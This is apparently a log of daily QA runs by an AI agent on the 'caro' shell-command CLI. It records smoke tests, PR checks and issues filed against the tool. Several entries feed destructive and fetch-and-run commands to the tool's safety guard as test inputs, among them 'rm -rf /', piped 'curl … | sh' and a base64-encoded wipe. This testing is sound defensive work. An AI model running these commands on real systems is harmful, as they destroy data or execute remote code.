- `caro shell-init` (no argument) → **PASS**: clap usage error, exit 2.
- Investigated and **not filed**: one early `shell-init bash` call in this run showed the AI-keybinding block missing despite `ai.enabled = true` in config. 5 immediate retries against fresh `$HOME` directories all showed it present. Traced to this session's own Bash-tool usage (an `export HOME=...` from one shell call not carrying over to the next tool call, per this harness's "shell state does not persist" behavior) rather than a caro defect — not reproducible against the binary, so no issue filed.

### Findings

None. No new issue filed this run.

### Followups

- Coverage matrix: surface #4 now tested 2026-12-01 (PASS). Next Slot C tie (2026-05-07, lowest # first): surface #5 (`caro init` setup wizard) or #9 (CaroML `new/check/list/jobs`).
- Surface #20 (Ollama) stays untestable in this sandbox — `ollama` binary absent, not just the model. Consider removing it from automatic Slot C rotation (or documenting the permanent skip) if this persists across future runs.
- `zsh`/`fish` are not installed in this sandbox; shell-init output for those two shells is checked only by static read, never executed. No action — flagging for awareness only.

---

## 2026-11-30 — Scheduled run (Slot A + Slot B + Slot C)

> Folded from #1798 into this state on 2026-11-30. The run read main's May copy, not this state, and used the branch `claude/peaceful-hopper-ju4jus`. It filed one new issue, #1797 (P2). Static reading of main confirms its cause: `src/backends/static_matcher.rs` has a fixed template (pattern 63) with `du -ah . | sort -rh | head -10`, so the path and count are not bound to the user's request. It is the same class as #1662 and #1663 (a template that drops or invents a value), and as the CSV observation of the inference stack session. No earlier issue covers this pattern. Its `guard` checks belong to surface 36 here, not a new surface 33 (surface 33 is `caro ai` decision gates), and the run's claim that 7 earlier issues for the CPU stub closed without a fix was not re-checked. The stub failure is #1269 (#1760 and #1792 are related). Its FLAKE-001 note (model downloaded) is recorded as an observation; the flake is not marked resolved.

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B + C. The run read main's May copy, so it counted a gap since 2026-05-07; this state has daily entries. Slot B covered the newest merges only.

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** ([duration omitted])
- `caro --version` → **PASS**: `caro 1.5.0 (aa1b0e6 2026-11-02)` (matches CHANGELOG top release 1.5.0)
- `caro --help` → **PASS**: lists the new `guard` (experimental) and `export` subcommands
- `caro doctor` → **PASS**: reports proxy, no model, guard hook not installed, no ready backend
- `caro -p 'list files in current directory' --dry-run` → **PASS** (static matcher, `ls -la`, [duration omitted])
- Follow-up: `--backend embedded -p 'show the 3 largest files under /var/log sorted by size'` → static matcher answers `du -ah . | sort -rh | head -10` with `Confidence: 1.00`. It drops the path and the count → **#1797** (P2).

### Slot B — Recent diff

| PR | Surface | Check | Result |
|---|---|---|---|
| #1740 | `caro config reset <key>` | set safety strict + log_level debug, `reset safety` → safety Moderate, log_level stays Debug; `reset bogus` → Unknown key error | PASS |
| #1737 | `caro test --help` backends | help lists `[possible values: static, embedded]`; `--backend ollama` → exit 2 | PASS |
| #1710 | `caro ai --once` no-prompt error | text names `caro ai --once "list files"` / stdin, no `-p` | PASS |
| #1683/#1687 | `caro guard test` | `rm -rf /` → critical/deny/floor, exit 2; `curl … \| sh` → critical/deny; `ls -la` → safe/none | PASS |
| #1706 | platform `ls --version` timeout | not exercised (needs a hung `ls`) | skipped |

Added surface #33 (`caro guard`) to the coverage matrix.

### Slot C — `caro ai --once` (surface #10, first test)

- Help text is clear. Session store at `$XDG_DATA_HOME/caro/ai_sessions.json` is created.
- The model now downloads ([size omitted] GGUF), but every prompt (`list files in current directory`, `show disk usage`, `find all .log files…`, stdin) returns `Error: backend error: Clarification needed: What exactly should be deleted?`, exit 1. `--new-session` and a clean HOME give the same result.
- The main path has the same root cause: `caro -p 'rename every jpeg in this folder to lowercase' --dry-run` prints `What exactly should be deleted?`.
- Root cause: `src/backends/embedded/cpu.rs:59-70` is a placeholder. It sleeps [duration omitted] and returns canned JSON keyed on `prompt.contains("rm")`/`"delete"`; the system prompt contains those words, so every query hits the first branch. On Linux x86_64 this is the only embedded backend (`embedded-cpu` = candle; llama_cpp is MLX-only).
- Already tracked: **#1760** (open, P1, same commit aa1b0e6) and **#1792** (exit code / "backend error" framing). No new filing. Note: 7 earlier issues for this defect were closed without a fix (#1277, #1355, #1473, #1500, #1523, #1673, #1735).

### Findings

- [#1797](https://github.com/wildcard/caro/issues/1797) — `cli: static matcher "largest files" pattern drops the target directory and count` (P2)
- Reproduced, not refiled: #1760 (P1, Linux embedded backend is a stub), #1792.

### Followups

- FLAKE-001 (model download) did not reproduce — marked candidate for resolution.
- #1044 (CLAUDE.md version banner) is now closed; watch list updated.
- Branch drift: the routine prompt asks for `claude/qa-rotation-<DATE>`, but this session's harness restricts pushes to `claude/peaceful-hopper-ju4jus`. The run used the harness branch.
- `.claude/memory/qa_agent_role.md` still does not exist; no prompt drift to reconcile.
- The routine prompt says website surfaces are #10/#11/#12; in the matrix they are #25/#26/#31. The matrix numbering was followed.
- Next Slot C candidates (never tested, lowest #): #11 `caro ai --continue-session`, #12 `caro assess` (already reported as stubbed in #1763).

---

## 2026-11-29 — Scheduled run (Slot A + Slot C)

> Folded from #1795 into this state on 2026-11-29. The run read this state with `bin/routine-status state get`, chose its Slot C surface from it, and wrote only its own rows on the branch `claude/peaceful-hopper-dsiq3h`. It filed no issue. Its stub failures are #1269 (#1760 and #1792 are related open issues). Its note that the static matcher answers "count lines in all rust files under src" with `wc $(find . -name '*.txt')` at confidence 1.0 is the same class as #1662 (a matcher template that drops or invents a value). It is an observation, not a filed issue; the command it quotes was not run. The hook friction it notes (a commit verb inside a string blocked on `main`) is harness behaviour and fails closed.

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + C (no Slot B: no PRs merged since the 2026-11-28 run; last merge is still #1740, 2026-11-02).
**State source**: `state/qa-rotation/` on `automation/routine-status` (per `.claude/automation/CONTRACT.md` section 5), read with `bin/routine-status state get`. This file on `main` is the May bootstrap copy. This entry holds only this run's rows, for folding into the status branch.

### Slot A — Smoke
- `cargo build --release --features embedded-cpu` → **PASS**
- `caro --version` → **PASS**: `caro 1.5.0 (aa1b0e6 2026-11-02)`
- `caro --help` → **PASS** (exit 0; `guard` and `export` listed)
- `caro doctor` → **PASS** (exit 0; advisory: no model at start, no Ollama, guard hook not installed)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: `ls -la` from the static matcher. The embedded model downloaded later in the run (FLAKE-001 did not recur).

### Slot B — Recent diff
Skipped: no merges since 2026-11-28. The run first read main's stale May copy, so it re-checked the newest merges before it found the state branch. All PASS, nothing new:
- #1740 `config reset telemetry.enabled` → default (false); unknown key exits 1 and lists the valid keys.
- #1737 `caro test --help` → `[possible values: static, embedded]`.
- #1710 `caro ai` with no prompt → suggests `caro ai --once "list files"`, exit 1.
- #1687 / #1683 `caro guard test` → `$'rm -rf /'` and `eval "$(… | base64 -d)"` deny rc=2 (floor), `bash <(curl …)` ask rc=3, a decode-and-print literal and `ls -la` none rc=0. `guard audit verify` with no log prints a clear message.
- #1588 website → `/` and `/es/` carry `og:image`, `twitter:card` and a `text/markdown` alternate link; `/index.md`, `/es.md`, `/og/index.png` and `/og/es.png` are 200 with the correct content type.

### Slot C — #34 Executor timeout / guard hooks / loop budget enforcement (#1470) (never tested before)
Lowest live "never" row. #20 needs Ollama.
- **PASS**: `cargo test --lib execution::executor` → 9 passed, including `test_timeout_kills_hung_command`, `test_timeout_kills_background_descendant_holding_pipes` and `test_timeout_gives_command_no_stdin`.
- **PASS**: `.claude/hooks/tests/guard-hooks.test.sh` → 22 passed with jq, and 22 passed with `CARO_HOOKS_NO_JQ=1` (python3 parser).
- **PASS**: `tests/harness/loop.test.sh` → 11 passed (stub `claude`; no real agent ran).
- **PASS (live)**: `block-main-commits.sh` with a real PreToolUse payload on `main` → exit 2 for a commit, exit 0 for `git status`. The session's own installed hook also fired.
- Observation, not filed: the installed hook blocked two Bash calls that only carried the commit verb inside a string (an `echo` of a JSON payload, and a Python heredoc that wrote this log) while on `main`. The hook matches the text anywhere in the command, not only a real commit. Harness friction only; it fails closed.

### Findings
None this pass. Re-observed known bugs only: `caro ai --once` and `caro -p '<non-static prompt>' --dry-run` give "What exactly should be deleted?" for every prompt (CPU stub, #1269 / #1760), and `ai --once` reports it as an error with exit 1 (#1792). The static matcher gives `wc $(find . -name '*.txt')` for "count lines in all rust files under src" at confidence 1.0 (same class as #1662 and the 11-27 observation).

### Followups
- Prompt drift (as on 11-23 to 11-28): the stored prompt says to read and write memory in `.claude/memory/qa-*.md` via a PR. `CONTRACT.md` section 5 says `bin/routine-status state get/put`. This session may push only to `claude/peaceful-hopper-dsiq3h`, so the state branch was not written. The owner must fold this entry.
- Next "never" row: #20 (needs Ollama, still blocked). After that, the oldest dated rows are #4 `shell-init`, #5 `init` and #9 CaroML `new/check/list/jobs` (2026-05-07).

---

## 2026-11-28 — Scheduled run (Slot A + Slot C)

> Folded from #1794 into this state on 2026-11-28. The run read this state with `bin/routine-status state get`, chose its Slot C surface from it, and wrote only its own rows on the branch `claude/peaceful-hopper-78e0b4`. It filed no issue. Its observation that `run_caroml_export` in `src/main.rs` writes lock commands without a safety re-check is consistent with a reading of main: the function has no safety, validation or risk call. It was not tested with a tampered lock, and it is the same class as #1784. Its other failures are known: the CPU stub (#1269, #1760, #1792), mock `echo` steps (#1777), the `caro upgrade` header (#1778) and the swallowed `--output` flag (#1697).

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + C (no Slot B: no PRs merged since the 2026-11-27 run; last merge is still #1740, 2026-11-02).
**State source**: `state/qa-rotation/` on `automation/routine-status` (per `.claude/automation/CONTRACT.md` section 5), read with `bin/routine-status state get`. This file on `main` is the May bootstrap copy. This entry holds only this run's rows, for folding into the status branch.

### Slot A — Smoke
- `cargo build --release --features embedded-cpu` → **PASS**
- `caro --version` → **PASS**: `caro 1.5.0 (aa1b0e6 2026-11-02)`
- `caro --help` → **PASS** (exit 0; `guard` and `export` listed)
- `caro doctor` → **PASS** (exit 0; advisory: no model at start, no Ollama, guard hook not installed)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: `ls -la` from the static matcher. The embedded model downloaded later in the run (FLAKE-001 did not recur).

### Slot B — Recent diff
Skipped: no merges since 2026-11-27. The run first read main's stale May copy, so it re-checked the 11-02 to 10-27 merges before it found the state branch. All PASS, nothing new:
- #1740 `config reset safety` → back to Moderate; unknown key exits 1 and lists the valid keys.
- #1737 `caro test --help` → `[possible values: static, embedded]`.
- #1710 `caro ai` with no prompt → suggests `caro ai --once "list files"`, exit 1.
- #1687 / #1683 `caro guard test` → `curl … | sh` deny rc=2, `wget … | sudo bash` deny rc=2, `bash <(curl …)` ask rc=3, `ls -la` none rc=0.

### Slot C — #35 `caro export` platform runbook writer (never tested before)
Lowest live "never" row. #20 needs Ollama; #34 has no single CLI entry point.
- **PASS**: no lock → `run `caro generate disk` first`, exit 1. Missing task, unknown platform (`bogus`) and a platform with no active variant (`macos`) each exit 1 with a clear message. No argument → clap usage, exit 2.
- **PASS**: `caro export disk` writes `tasks/disk.linux.sh` (shebang, `set -euo pipefail`, TASK/WHY/DO comments). `-o out/run.sh` creates the missing parent directory.
- Known, not filed: the steps are mock `echo "<intent>"` lines (#1777). The header says `` `caro upgrade` to refresh `` (#1778).
- Observation, not filed: `run_caroml_export` (`src/main.rs`) writes lock commands without a safety re-check. Same class as #1784. A tampered-lock test was not run in the sandbox.

### Findings
None this pass. Re-observed known bugs only: `caro ai --once` gives "What exactly should be deleted?" for every prompt (#1269 / #1760), and as an error with exit 1 (#1792). `caro -p 'show git status' --dry-run` (auto backend) prints the same stub question, exit 0 (covered by #1269 and #1792's title). `guard test '<cmd>' --output json` swallows the flag (#1697); the swallowed words also add a second pattern match.

### Followups
- Prompt drift (as on 11-23 to 11-27): the stored prompt says to read and write memory in `.claude/memory/qa-*.md` via a PR. `CONTRACT.md` section 5 says `bin/routine-status state get/put`. This session may push only to `claude/peaceful-hopper-78e0b4`, so the state branch was not written. The owner must fold this entry. The stored prompt should be updated to read state first; this run lost time re-testing known surfaces because it read main's copy first.
- Next "never" rows: #34 executor timeout / guard hooks / loop budget. #20 stays blocked (no Ollama).

---

## 2026-11-27 — Scheduled run (Slot A + Slot C)

> Folded from #1793 into this state on 2026-11-27. The run chose its Slot C surface from this state and wrote only its own rows on the branch `claude/peaceful-hopper-t2mkhh`. It filed one new issue, #1792 (P2). Checked against main by static reading: `run_ai_once` in `src/ai/runner.rs` maps every generator error with `anyhow!("backend error: {}", e)`, while `src/backends/mod.rs` has a typed `NeedsClarification` error, so a clarification prints as an error and exits 1. No earlier issue covers it. The wrong question text for every prompt is the CPU stub of #1269 (#1760 is an open duplicate). The run's note on a regex hit with confidence 1.0 that drops a constraint is an observation, not a filed issue.

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + C (no Slot B: no merges since the 2026-11-26 run; last merge is still #1740, 2026-11-02).
**State source**: `state/qa-rotation/` on `automation/routine-status` (per `.claude/automation/CONTRACT.md` section 5), read with `git show`. This file on `main` is the May bootstrap copy. This entry holds only this run's rows, for folding into the status branch.

### Slot A — Smoke
- `cargo build --release --features embedded-cpu` → **PASS**
- `caro --version` → **PASS**: `caro 1.5.0 (aa1b0e6 2026-11-02)`
- `caro --help` → **PASS** (exit 0)
- `caro doctor` → **PASS** (exit 0; advisory: no model, no Ollama)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: `ls -la` from the static matcher

### Slot B — Recent diff
Skipped. No PRs merged since 2026-11-26 (search `is:pr is:merged merged:>=2026-11-26` gives 0).

### Slot C — #33 `caro ai` decision gates (#1459) (never tested before)
Lowest live "never" row. #20 needs Ollama, which the sandbox does not have.
- **PASS**: `tests/clarification_gate_contract.rs` (2 passed); lib tests for `decision::`, `prompts::intent`, `risk_judge`, `calibration` (48 passed).
- **PASS**: main path. A non-static prompt (`rename every jpeg in this folder to include its exif date`) prints the question with no `Error:` prefix, exit 0. `--output json` gives `{"needs_clarification": true, "p": 0.9, "question": ...}`, exit 0.
- **PASS**: static matcher reports measured confidence (`Confidence: 1.00` for a regex hit in `--verbose`).
- **FAIL**: `caro ai --once` with the same prompt prints `Error: backend error: Clarification needed: …` and exits 1. `src/ai/runner.rs:121` wraps every generator error as `backend error`, so the typed gate is lost. Filed #1792 (P2).
- Not filed (known): the question text is wrong for every prompt (CPU stub, #1269 / #1760). `caro --output json ai --once …` and `caro --verbose doctor` route the subcommand words into the prompt (#1163).
- Not filed (observation): `compress the logs folder but skip anything older than a week` gets `tar -czf archive.tar.gz directory/` at confidence 1.00 from a regex match. The age filter is dropped. Regex hits always score 1.0 by design (#1461).

### Findings
- [#1792](https://github.com/wildcard/caro/issues/1792) — ai: `caro ai --once` reports a clarification question as "Error: backend error", exit 1 (P2)

### Followups
- Prompt drift (as on 11-23 to 11-26): the stored prompt says to store memory in a PR. `CONTRACT.md` section 5 says `bin/routine-status state put`. This session may push only to `claude/peaceful-hopper-t2mkhh`, so the state branch was not written. The owner must fold this entry.
- Next "never" rows: #34 executor timeout / guard hooks, #35 `caro export`. #20 stays blocked (no Ollama).
- Static-matcher regex confidence of 1.0 on a prompt with a dropped constraint may be worth a calibration look under epic #1460.

---

## 2026-11-26 — Scheduled run (Slot A + Slot B + Slot C)

> Folded from #1791 into this state on 2026-11-26. The run read this state with `bin/routine-status state get`, chose its Slot C surface from it, and wrote only its own rows on the branch `claude/peaceful-hopper-s11npz`. It filed one new issue, #1790 (P1). Checked against main by static reading: `homebrew-tap/Formula/caro.rb` caveats tell users to run `caro --completion <shell>` (the CLI has a `completion` subcommand, as in #1787); `homebrew-tap/README.md` and `.github/workflows/update-homebrew.yml` say `brew tap wildcard/caro https://github.com/wildcard/caro.git`, while `website/src/pages/docs/installation.astro` says `brew install wildcard/tap/caro`, so the docs name two different taps. The run's claims about live asset URLs and checksums were not re-checked here. No earlier issue covers it.

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B + C.
**State source**: `state/qa-rotation/` on `automation/routine-status` (per `.claude/automation/CONTRACT.md` section 5), read with `bin/routine-status state get`. This file on `main` is the May bootstrap copy. This entry holds only this run's rows, for folding into the status branch.

### Slot A — Smoke
- `cargo build --release --features embedded-cpu` → **PASS**
- `caro --version` → **PASS**: `caro 1.5.0 (aa1b0e6 2026-11-02)`
- `caro --help` → **PASS** (`guard` and `export` listed, `assess` absent)
- `caro doctor` → **PASS** (advisory: no model, no Ollama, guard hook not installed)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: `ls -la` from the static matcher. The run also downloaded the embedded model to the cache.

### Slot B — Recent diff
No merges since 2026-11-02 (last: #1740). Re-checked, all PASS:
- #1740 `config reset <key>`: `set safety strict` then `reset safety` gives Moderate; an unknown key exits 1 with the valid-key list.
- #1737 `test --help`: `[possible values: static, embedded]`.
- #1710 `caro ai` with no prompt: names `caro ai --once "list files"`, exit 1.
- #1687 / #1683 `guard test`: `curl … | sh` and `wget -qO- … | bash` give critical/deny; `ls -la` gives safe/none.

### Slot C — #28 Homebrew tap formula (never tested before)
I first started Slot C on #10 from main's May copy, then read the live state: #10 was tested 2026-11-21. So I switched to #28, the lowest live "never" row that the sandbox can test (#20 needs Ollama). `brew` is not installed, so the checks are static plus the release assets.
- **PASS**: `version "1.5.0"`; all four asset URLs return 200; all four `sha256` values match the downloaded assets; the formula `test do` (`caro --version` contains `caro 1.5.0`) passes on the linux-amd64 asset.
- **FAIL**: the caveats (`homebrew-tap/Formula/caro.rb:50-52`) and the tap README tell users to run `caro --completion <shell>`. It exits 2 with a clap error. Same wrong flag as #1787 (install.sh only). Filed #1790 (P1).
- **FAIL** (same issue): the tap README and `update-homebrew.yml` say `brew tap wildcard/caro https://github.com/wildcard/caro.git`. The formula is nested at `homebrew-tap/Formula/`, which brew does not search. README and /docs/installation use a third name, `wildcard/tap/caro`. Whether `wildcard/homebrew-tap` exists was not checked (GitHub access is limited to `wildcard/caro`).
- Side check of #10 `caro ai --once` with the model now in the cache: every prompt (also with `--new-session`) gives `Clarification needed: What exactly should be deleted?`, exit 1. Known open #1760 / #1269 (CPU stub, `cpu.rs:63`). Not re-filed.

### Findings
- [#1790](https://github.com/wildcard/caro/issues/1790) — install: Homebrew formula caveats use `caro --completion`; tap README points brew at a layout it cannot read (P1, release-gap)

### Followups
- Prompt drift (as on 11-23 to 11-25): the stored prompt says to store memory in a PR, but `CONTRACT.md` section 5 says `bin/routine-status state put`. This session may push only to `claude/peaceful-hopper-s11npz`, so the state branch was not written. The owner must fold this entry.
- Prompt drift: the stored prompt says website surfaces are #10, #11 and #12. In the matrix they are #25, #26 and #31.
- Next "never" rows: #33 `caro ai` decision gates, #34 executor timeout / guard hooks, #35 `caro export`.

---

## 2026-11-25 — Scheduled run (Slot A + Slot B + Slot C)

> Folded from #1789 into this state on 2026-11-25. The run chose its Slot C surface from this state and wrote only its own rows on the branch `claude/peaceful-hopper-y1yhxh`. It filed three new issues, all P1. Checked against main by static reading: #1787 is confirmed (`install.sh` writes `eval "$(caro --completion bash)"`, and the CLI has a `completion` subcommand, not a `--completion` flag). #1788 is confirmed in code (`install.sh` sets `SAFETY_LEVEL` and writes `CARO_SAFETY_LEVEL`; the only reader, `merge_with_env` in `src/config/mod.rs`, has no caller in `src`, only in benchmarks); it is related to #1771. #1786 is confirmed in the repo: `website/src/pages/docs/installation.astro` lists `caro.sh/install.sh`, `cargo install cmdai` and `caro-darwin-arm64`; the live 404s were not re-checked here. No earlier issue covers any of the three. The run's sandbox proxy limit for the connectivity check of `install.sh` is an environment limit, so it is not recorded as a flake.

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B + C.
**State source**: `state/qa-rotation/` on `automation/routine-status` (per `.claude/automation/CONTRACT.md` section 5). This file on `main` is the May bootstrap copy. This entry holds only this run's rows, for folding into the status branch.

### Slot A — Smoke
- `cargo build --release --features embedded-cpu` → **PASS** ([duration omitted])
- `caro --version` → **PASS**: `caro 1.5.0 (aa1b0e6 2026-11-02)`
- `caro --help` → **PASS** (exit 0; `guard` and `export` listed, `assess` absent)
- `caro doctor` → **PASS** (exit 0; advisory: no model, no Ollama, guard hook not installed)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: `ls -la` from the static matcher

### Slot B — Recent diff
No merges since 2026-11-02 (last: #1740). Re-checked, all PASS:
- #1740 `config reset <key>`: set/reset `safety` and `log_level`; unknown key exits 1 with the valid-key list.
- #1737 `test --help`: `[possible values: static, embedded]`.
- #1710 `caro ai` with no prompt: names `caro ai --once "list files"`, exit 1.
- #1687 / #1683 `guard test`: `curl … | bash` deny rc=2; `bash <(curl …)` ask rc=3; `ls -la` none rc=0. `guard audit verify` with an empty log reports "no decisions logged yet". The floor reason text is still open #1772.

### Slot C — #27 Install script `install.sh` (never tested before)
I first ran Slot C on #10 from main's May copy, then read the live state: #10 was tested 2026-11-21. So I switched to #27, the lowest live "never" row that the sandbox can test (#20 needs Ollama).
- Ran `install.sh` in an isolated `HOME` and `CARO_INSTALL_DIR`, cargo hidden from `PATH`, stdin closed (non-interactive).
- The connectivity check fails in this sandbox (`https://github.com` answers 400 through the proxy). This is an environment limit, not filed. With only that function stubbed in a scratch copy: release lookup v1.5.0, download, **checksum verified**, binary runs (`caro 1.5.0 (d705666 2026-10-12)`).
- **FAIL**: it writes `eval "$(caro --completion bash)"` to `.bashrc`. The flag does not exist, so each new shell prints a clap error and no completion is set. Filed #1787 (P1).
- **FAIL**: it writes `export CARO_SAFETY_LEVEL="strict"` and prints "Safety level set to: strict". caro never reads the variable (`merge_with_env` has no caller) and runs Moderate. Filed #1788 (P1). It is related to #1771 (config value ignored).
- **FAIL** (website, found while tracing the install URLs): the /docs/installation commands are dead: `caro.sh/install.sh` 404 (fails silently with `| sh`), `cargo install cmdai` (old 0.1.0 crate) and the `caro-darwin-arm64` asset 404. Filed #1786 (P1). The homepage `setup.caro.sh` and README paths work.
- Side check of #10 `caro ai --once "list files in current directory"`: no output while it starts the model download. `caro -p` answers the same prompt at once from the static matcher. These are known issues #1179, #1408 and #1272. Not re-filed.

### Findings
- [#1786](https://github.com/wildcard/caro/issues/1786) — docs: /docs/installation install commands are dead (P1, release-gap)
- [#1787](https://github.com/wildcard/caro/issues/1787) — install: install.sh writes `caro --completion`, which errors on every new shell (P1, release-gap)
- [#1788](https://github.com/wildcard/caro/issues/1788) — install: installer claims Strict via `CARO_SAFETY_LEVEL`, caro ignores it (P1, release-gap)

### Followups
- Prompt drift, as for #1783 and #1785: the stored prompt says to store memory in a PR, but `CONTRACT.md` section 5 says `bin/routine-status state put`. This session may push only to `claude/peaceful-hopper-y1yhxh`, so the state branch was not written. The owner must fold this entry.
- Prompt drift: the stored prompt names `scripts/install.sh`. The script is at the repo root (`install.sh`).
- `caro --verbose config get safety` is treated as a prompt, not the `config` subcommand. That is open #1163. Not re-filed.
- `delete all log files in this directory` and `remove all node_modules folders recursively` are blocked as "adversarial: Remove all files". Possible false positive in the intent gate. Not filed; a later Slot C on #29 can check it.
- Next: #28 Homebrew tap formula and #35 `caro export` are still "never".

---

## 2026-11-24 — Scheduled run (Slot A + Slot B + Slot C)

> Folded from #1785 into this state on 2026-11-24. The run took its Slot C choice from this state and wrote only its own rows on its branch `claude/peaceful-hopper-8u06ui`. It filed one new issue, #1784 (P1, safety). Static reading of main confirms it: `dispatch_resolution` in `src/caroml/jobs.rs` passes an external alias's command straight to `CommandExecutor::execute`, and `src/execution/executor.rs` has no safety validation, while the module comment in `jobs.rs` says the safety validator scans the resolved command. No earlier issue covers it. A Carofile is a file the user or a repository supplies, so the risk is to anyone who runs `caro do` on an untrusted Carofile. The fix is a safety decision for the owner. Its `caro ai --once` and embedded-backend failures are the CPU stub of #1269.

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B + C.
**State source**: `state/qa-rotation/` on `automation/routine-status` (per `.claude/automation/CONTRACT.md` section 5). This file on `main` is the May bootstrap copy. This entry holds only this run's rows, for folding into the status branch.

### Slot A — Smoke
- `cargo build --release --features embedded-cpu` → **PASS** ([duration omitted])
- `caro --version` → **PASS**: `caro 1.5.0 (aa1b0e6 2026-11-02)`
- `caro --help` → **PASS** (exit 0; `guard` and `export` listed)
- `caro doctor` → **PASS** (exit 0; advisory: no ready backend before the model download)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: `ls -la` from the static matcher in [duration omitted]
- The model (qwen2.5-coder-1.5b q4_k_m) downloaded later in the run. FLAKE-001 did not recur.

### Slot B — Recent diff
No merges since 2026-11-02 (last: #1740). The 2026-11-23 run already covered #1740, #1737, #1710, #1687 and #1685. I re-checked them:
- #1740 `config reset <key>` → PASS (set/reset `safety` and `log_level`; unknown key exits 1 with the valid-key list)
- #1737 `test --help` → PASS (`[possible values: static, embedded]`)
- #1710 `caro ai` with no prompt → PASS (message names `caro ai --once "list files"`, exit 1)
- #1687 normalization views → PASS (`r""m -rf /` deny; `curl | bash` deny rc=2; `bash <(curl …)` ask rc=3; `ls` none rc=0)
- #1685/#1686 guard log → PASS (one Claude hook payload logged; `guard audit verify` = CHAIN INTACT; `guard report` counts it)
- The JSON reason for `curl … | bash` still adds "targets a catastrophic, irrecoverable location". That is open #1772. Not re-filed.

### Slot C — #23 `caro do` Carofile job runner (and #19 embedded quality)
- #19 (oldest 'never'): `caro -b embedded -p 'convert every flac file in music to mp3 with ffmpeg' --dry-run` → `What exactly should be deleted?`. Any prompt the static matcher misses hits the `cpu.rs` stub. FAIL, open #1269. `caro ai --once` fails the same way for every prompt (#1760, a duplicate of #1269).
- #23 `caro do`: `jobs` lists JOBs. A bad `RUN` alias gives a line-numbered error. `do <job|alias|native|bare> --dry-run` prints the right plan.
- **FAIL**: external aliases (`USE "<cmd>" AS x`) go to `CommandExecutor::execute` with no safety validation. The docs and the `jobs.rs` module comment say safety scans them. `--dry-run` of `USE "rm -rf /"` shows no risk. Filed #1784 (P1). I did not execute any alias. A live harmless proof was blocked by the sandbox policy, which is correct.

### Findings
- [#1784](https://github.com/wildcard/caro/issues/1784) — safety: `caro do` runs Carofile `USE "<command>"` aliases with no safety validation (P1, release-gap)

### Followups
- Prompt drift: the stored prompt says to store memory in a PR. The in-repo `.claude/automation/CONTRACT.md` section 5 says to use `bin/routine-status state put`. This session may push only to `claude/peaceful-hopper-8u06ui`, so the state branch was not written. The owner must fold this entry, as for #1783.
- `caro run` (`src/caroml/runner.rs` `execute_plan`) also ignores the lock's `risk_level`. It is noted in #1784. A later Slot C on #21 can confirm it with a hand-edited lock in `--dry-run`.
- Static matcher quality, seen in passing: `count lines in every markdown file under docs` → `wc -l README.md`; `compress the logs folder` → `tar -czf archive.tar.gz directory/`. Similar to open #1767. Not filed.

---

## 2026-11-23 — Scheduled run (Slot A + Slot B + Slot C)

> Folded from #1783 into this state on 2026-11-23. The run read main's May copy and used the branch `claude/peaceful-hopper-44t2sh`. It filed one new issue, #1782 (P1). Static reading of main confirms it: `bundled_source_dir()` in `src/caroml/skill.rs` returns the relative path `.claude/skills/caro-scaffold`, and `Cargo.toml` `include` has no `.claude/` entry, so the source exists only when run from the repo root. No earlier issue covers it. Its Slot B checks are help and error-message checks, so no other surface changes. The run's stale coverage dates (it read main's May copy) are not folded; only its own rows are.

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B + C.

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** ([duration omitted])
- `caro --version` → **PASS**: `caro 1.5.0 (aa1b0e6 2026-11-02)`
- `caro --help` → **PASS**: all subcommands listed (`assess` absent, matches the 1.5.0 README note)
- `caro doctor` → **PASS**: advisory only (no model, no Ollama), exit 0
- `caro -p 'list files in current directory' --dry-run` → **PASS**: `ls -la` from the static matcher in [duration omitted]

### Slot B — Recent diff

The last log entry on `main` is 2026-05-07 (see #1603: later QA memory PRs did not merge). 50 commits landed since then. I spot-checked the newest feature and fix merges:

- #1740 `caro config reset <key>` → **PASS**: set `log_level debug`, reset to `Info`. An unknown key exits 1.
- #1737 `caro test --help` → **PASS**: lists only `static, embedded`.
- #1710 `caro ai` with no prompt → **PASS**: the error suggests `caro ai --once "..."` or stdin, not `-p`. Exit 1.
- #1687 safety normalization → **PASS** with `caro guard test`: `bash <(curl …)` is high/ask. `eval "$(echo cm0gLXJmIC8= | base64 -d)"` is critical/deny with floor. A plain `echo … | base64 -d` is safe.
- #1685 `caro guard audit verify/tail/report` → **PASS** on an empty log only. Flagged in the matrix for a populated-log pass.

### Slot C — `caro skill install` (matrix #24)

The matrix row with the oldest date is #10 (`caro ai --once`). Open issue #1760 already tracks it, and recent QA issues cover #11–#17. I picked #24 instead: it was never tested and has no QA issue.

- From the repo root: install and uninstall work. Both files are copied to `~/.claude/skills/caro-scaffold/`.
- From any other directory, including `src/`: `Error: skill source not found at .claude/skills/caro-scaffold`, exit 1.
- Cause: `src/caroml/skill.rs:34` uses a relative source path. `Cargo.toml` `include` has no `.claude/`, so crates.io users never have the files.
- A second `uninstall` prints "No skill installed" and exits 0. That is fine.

### Findings

- [#1782](https://github.com/wildcard/caro/issues/1782) — `cli: caro skill install fails outside the caro repo root` (P1)

### Followups

- Prompt drift: the routine prompt asks for the model ID `claude-sonnet-4-6` in issue and PR bodies. The harness forbids model IDs in pushed artifacts, so this run omitted it. `qa_agent_role.md` is still not on `main`.
- Prompt drift: the routine prompt names branch `claude/qa-rotation-<date>`. The session pins `claude/peaceful-hopper-44t2sh`, so this run used that branch.
- The memory files on `main` lag behind the daily runs (#1603). Coverage dates here can be older than the real last test. Check the recent `qa`-labelled issues before you pick Slot C.
- FLAKE-001 is not reproducible with the current smoke prompt (static matcher). Use an LLM-only prompt to exercise the model download again.

---

## 2026-11-22 — Scheduled run (Slot A + Slot C)

